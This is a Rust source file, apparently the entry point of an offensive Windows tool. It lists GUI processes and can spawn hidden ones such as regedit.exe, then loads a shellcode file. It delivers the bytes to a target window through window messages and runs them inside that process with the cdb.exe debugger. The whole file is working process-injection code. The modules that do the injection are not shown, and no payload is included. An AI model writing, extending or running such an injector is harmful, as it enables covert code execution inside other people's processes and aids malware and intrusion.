mod cdb;
pub mod inject;
pub mod message;
pub mod spawn;
pub mod thread_enum;
pub mod window_enum;

use crate::inject::execute_shellcode;
use crate::message::send_message;
use crate::window_enum::{GUIWindow, enum_top_level_windows_proc};
use std::error::Error;
use std::ffi::c_void;
use std::fs::File;
use std::io::Read;
use widestring::U16CString;

use crate::spawn::start_hidden_process;
use clap::{Args, Parser, Subcommand};
use std::path::PathBuf;
use windows::Win32::Foundation::{HWND, LPARAM};
use windows::Win32::UI::WindowsAndMessaging::EnumWindows;

//const RAW_DATA: [u8; 8] = [0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC];

#[derive(Parser, Debug)]
#[command(author, version, about, long_about = None)]
struct Cli {
    #[command(subcommand)]
    command: Command,
}

#[derive(Subcommand, Debug)]
enum Command {
    /// List available target processes
    List,

    /// Run against a target process
    Run(RunArgs),

    /// Spawn a hidden Window
    Spawn(SpawnArgs),
}

#[derive(Args, Debug)]
struct RunArgs {
    #[command(flatten)]
    target: Target,

    /// Source file
    #[arg(short, long, value_name = "FILE")]
    shellcode: PathBuf,

    /// Path to cdb.exe
    #[arg(short, long, value_name = "FILE")]
    cdb_path: PathBuf,
}

#[derive(Args, Debug)]
struct SpawnArgs {
    /// Command to execute to spawn Window
    command: String,

    /// Source file
    #[arg(short, long, value_name = "FILE")]
    shellcode: PathBuf,

    /// Path to cdb.exe
    #[arg(short, long, value_name = "FILE")]
    cdb_path: PathBuf,
}

#[derive(Args, Debug)]
#[group(required = true, multiple = false)]
struct Target {
    /// Process ID
    #[arg(short, long)]
    pid: Option<u32>,

    /// Image name (e.g. notepad.exe)
    #[arg(short = 'i', long = "image")]
    image_name: Option<String>,
}

#[derive(Debug, PartialEq)]
enum TargetSel {
    Pid(u32),
    Image(String),
}

impl From<Target> for TargetSel {
    fn from(t: Target) -> Self {
        match (t.pid, t.image_name) {
            (Some(pid), None) => TargetSel::Pid(pid),
            (None, Some(name)) => TargetSel::Image(name),
            _ => unreachable!("Only one of --pid / --image can be passed"),
        }
    }
}

enum FindBy<'a> {
    ProcessId(u32),
    ImageName(&'a String),
}

fn lookup_process<'a>(window_list: &'a [GUIWindow], find_by: FindBy) -> Option<&'a GUIWindow> {
    window_list.iter().find(|window| match &find_by {
        FindBy::ProcessId(id) => window.process_id == *id,
        FindBy::ImageName(image_name) => {
            window.process_name.to_lowercase() == image_name.to_lowercase()
        }
    })
}

unsafe fn get_targets() -> Vec<GUIWindow> {
    let mut windows: Vec<GUIWindow> = Vec::new();

    unsafe {
        let _ = EnumWindows(
            Some(enum_top_level_windows_proc),
            LPARAM(&mut windows as *mut Vec<GUIWindow> as isize),
        );
    }
    windows
}

fn list_targets() {
    let windows_list = unsafe { get_targets().into_iter()};
    for window in windows_list {
        println!(
            "Process: {} (PID: {})",
            window.process_name, window.process_id
        );
        println!("WINDOW TITLE: {}", window.window_title);
        println!("-> HWND: {:#08X}", window.hwnd);
        println!("--------------------------------------------------");
    }
}

fn dump_hex_data(buffer: &mut &[u8]) {
    println!();
    for chunk in buffer.chunks(16) {
        // Hex column
        for j in 0..16 {
            match chunk.get(j) {
                Some(b) => print!("{:02X} ", b),
                None => print!("   "),
            }
        }

        print!(" ");

        // ASCII column: printable bytes as-is, everything else as '.'
        for &b in chunk {
            let c = if (0x20..=0x7E).contains(&b) {
                b as char
            } else {
                '.'
            };
            print!("{}", c);
        }

        println!();
    }
    println!();
}

fn main() -> Result<(), Box<dyn Error>> {
    let cli = Cli::parse();
    //let windows = unsafe { get_targets() };

    match cli.command {
        Command::List => list_targets(),
        Command::Run(args) => run(args.target.into(), &args.shellcode, args.cdb_path)?,
        Command::Spawn(args) => spawn(args.command, &args.shellcode, args.cdb_path)?,
    }

    Ok(())
}

fn run(
    target: TargetSel,
    shellcode: &std::path::Path,
    cdb_path: PathBuf,
) -> Result<(), Box<dyn Error>> {
    let windows_list = unsafe { get_targets() };
    let window: &GUIWindow = match &target {
        TargetSel::Pid(pid) => {
            let Some(window) = lookup_process(&windows_list, FindBy::ProcessId(*pid)) else {
                return Err(format!("no process with PID {pid}").into());
            };
            println!("[DEBUG] Target PID {pid}");
            window
        }
        TargetSel::Image(name) => {
            let Some(window) = lookup_process(&windows_list, FindBy::ImageName(&name.clone()))
            else {
                return Err(format!("no process named {name}").into());
            };
            println!("[DEBUG] Found {name} with PID {}", window.process_id);
            window
        }
    };

    println!("[DEBUG] Shellcode file: {}", shellcode.display());
    let cdb = U16CString::from_os_str(cdb_path.as_os_str())
        .map_err(|e| format!("Failed to parse to UTF-16 cdb_path: {e}"))?;

    let mut shellcode_buff = Vec::<u8>::new();
    File::open(shellcode)?.read_to_end(shellcode_buff.as_mut())?;

    dump_hex_data(&mut shellcode_buff.as_slice());

    send_message(HWND(window.hwnd as *mut c_void), &mut shellcode_buff);

    if !execute_shellcode(window.process_id, &mut shellcode_buff, cdb) {
        return Err("shellcode execution failed".into());
    }
    Ok(())
}

fn spawn(
    command: String,
    shellcode: &std::path::Path,
    cdb_path: PathBuf,
) -> Result<(), Box<dyn Error>> {
    let windows_list = unsafe { get_targets() };
    // Starting hidden process based on give command ex: "regedit.exe"
    let pid = start_hidden_process(&command)
        .map_err(|e| format!("failed to start process: {e}"))?;

    let window = lookup_process(&windows_list, FindBy::ProcessId(pid));
    let cdb = U16CString::from_os_str(cdb_path.as_os_str())
        .map_err(|e| format!("Failed to parse to UTF-16 cdb_path: {e}"))?;

    let mut shellcode_buff = Vec::<u8>::new();
    File::open(shellcode)?.read_to_end(shellcode_buff.as_mut())?;

    dump_hex_data(&mut shellcode_buff.as_slice());

    send_message(HWND(window.unwrap().hwnd as *mut c_void), &mut shellcode_buff);

    if !execute_shellcode(window.unwrap().process_id, &mut shellcode_buff, cdb) {
        return Err("shellcode execution failed".into());
    }

    Ok(())
}
